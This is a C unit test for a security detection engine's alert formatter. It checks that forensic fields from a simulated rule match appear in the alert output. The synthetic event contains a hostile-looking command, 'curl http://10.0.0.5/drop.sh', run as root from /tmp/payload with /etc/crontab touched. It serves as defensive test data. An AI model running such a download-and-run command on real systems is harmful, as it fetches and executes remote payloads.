#include "alerts.h"
#include "../rules/rule_runtime.h"

#include <assert.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

int main(void)
{
    static const uint8_t identifier[] = "sample_rule";
    static const uint8_t metadata_id[] = "GGR-TEST-0001";
    static const uint8_t author[] = "Example";
    static const uint8_t mitre[] = "T1059.004,T1105";
    static const uint8_t operation[] = "exec";
    static const uint8_t outcome[] = "success";
    static const uint8_t command_line[] = "curl http://10.0.0.5/drop.sh";
    static const uint8_t process_path[] = "/tmp/payload";
    static const uint8_t parent_name[] = "bash";
    static const uint8_t user_name[] = "root";
    static const uint8_t file_path[] = "/etc/crontab";
    static const uint8_t dst_ip[] = "10.0.0.5";
    struct gg_event_view event = {.timestamp = 42, .source = GG_SOURCE_PROCESS};
    struct gg_rule_match match = {
        .identifier = identifier, .identifier_size = sizeof(identifier) - 1,
        .metadata_id = metadata_id,
        .metadata_id_size = sizeof(metadata_id) - 1,
        .author = author, .author_size = sizeof(author) - 1,
        .mitre = mitre, .mitre_size = sizeof(mitre) - 1,
        .severity = GG_SEVERITY_HIGH, .confidence = GG_CONFIDENCE_MEDIUM,
        .actions = GG_ACTION_ALERT,
        .event = &event,
        .condition_count = 1,
        .conditions = {{.line = 9, .column = 4}},
    };
    struct gg_rule_runtime runtime = {.revision = 7, .source_hash = {0xab}};
    FILE *capture = tmpfile();
    int saved_stdout;
    char output[4096] = {0};

    event.values[GG_FIELD_EVENT_OPERATION] = (struct gg_event_value){
        .type = GG_VALUE_STRING, .available = true,
        .string = {operation, sizeof(operation) - 1},
    };
    event.values[GG_FIELD_EVENT_OUTCOME] = (struct gg_event_value){
        .type = GG_VALUE_STRING, .available = true,
        .string = {outcome, sizeof(outcome) - 1},
    };
    /* Forensic context: string, path, integer and boolean forms. */
    event.values[GG_FIELD_PROCESS_COMMAND_LINE] = (struct gg_event_value){
        .type = GG_VALUE_STRING, .available = true,
        .string = {command_line, sizeof(command_line) - 1},
    };
    event.values[GG_FIELD_PROCESS_PATH] = (struct gg_event_value){
        .type = GG_VALUE_PATH, .available = true,
        .string = {process_path, sizeof(process_path) - 1},
    };
    event.values[GG_FIELD_PROCESS_PARENT_NAME] = (struct gg_event_value){
        .type = GG_VALUE_STRING, .available = true,
        .string = {parent_name, sizeof(parent_name) - 1},
    };
    event.values[GG_FIELD_PROCESS_USER_NAME] = (struct gg_event_value){
        .type = GG_VALUE_STRING, .available = true,
        .string = {user_name, sizeof(user_name) - 1},
    };
    event.values[GG_FIELD_PROCESS_UID] = (struct gg_event_value){
        .type = GG_VALUE_INTEGER, .available = true, .integer = 0,
    };
    event.values[GG_FIELD_FILE_FULL_PATH] = (struct gg_event_value){
        .type = GG_VALUE_PATH, .available = true,
        .string = {file_path, sizeof(file_path) - 1},
    };
    event.values[GG_FIELD_FILE_MODE] = (struct gg_event_value){
        .type = GG_VALUE_INTEGER, .available = true, .integer = 0644,
    };
    event.values[GG_FIELD_NETWORK_DESTINATION_IP] = (struct gg_event_value){
        .type = GG_VALUE_STRING, .available = true,
        .string = {dst_ip, sizeof(dst_ip) - 1},
    };
    event.values[GG_FIELD_NETWORK_DESTINATION_PORT] = (struct gg_event_value){
        .type = GG_VALUE_INTEGER, .available = true, .integer = 443,
    };
    assert(capture != NULL);
    saved_stdout = dup(STDOUT_FILENO);
    assert(saved_stdout >= 0);
    assert(dup2(fileno(capture), STDOUT_FILENO) >= 0);
    emit_rule_match(&match, &runtime);
    assert(fflush(stdout) == 0);
    assert(dup2(saved_stdout, STDOUT_FILENO) >= 0);
    close(saved_stdout);
    rewind(capture);
    assert(fread(output, 1, sizeof(output) - 1, capture) > 0);
    fclose(capture);
    assert(strstr(output, "ALERT RULE=[sample_rule]") != NULL);
    assert(strstr(output, "RULE_ID=[GGR-TEST-0001]") != NULL);
    assert(strstr(output, "ACTION_ALERT=[1] ACTION_BLOCK=[0]") != NULL);
    assert(strstr(output, "SEVERITY=[high]") != NULL);
    assert(strstr(output, "CONFIDENCE=[medium]") != NULL);
    assert(strstr(output, "AUTHOR=[Example]") != NULL);
    assert(strstr(output, "MITRE=[T1059.004,T1105]") != NULL);
    assert(strstr(output, "OPERATION=[exec]") != NULL);
    assert(strstr(output, "OUTCOME=[success]") != NULL);
    assert(strstr(output, "PACK_REVISION=[7]") != NULL);
    assert(strstr(output, "PACK_HASH=[ab00") != NULL);
    assert(strstr(output, "EVIDENCE_COUNT=[1]") != NULL);
    /* Forensic context must reach the alert, not just the raw event stream. */
    assert(strstr(output, "COMMAND_LINE=[curl http://10.0.0.5/drop.sh]") != NULL);
    assert(strstr(output, "PROCESS_PATH=[/tmp/payload]") != NULL);
    assert(strstr(output, "PARENT_COMM=[bash]") != NULL);
    assert(strstr(output, "USER=[root]") != NULL);
    assert(strstr(output, "UID=[0]") != NULL);
    assert(strstr(output, "FILE=[/etc/crontab]") != NULL);
    assert(strstr(output, "FILE_MODE=[420]") != NULL);
    assert(strstr(output, "DST_IP=[10.0.0.5]") != NULL);
    assert(strstr(output, "DST_PORT=[443]") != NULL);
    /* Unset fields must be omitted rather than printed empty or as garbage. */
    assert(strstr(output, "NETWORK_PROTOCOL") == NULL);
    assert(strstr(output, "PARENT_PATH") == NULL);
    assert(strstr(output, "INDICATOR") == NULL);
    puts("PASS: generic rule alert formatting");
    return 0;
}
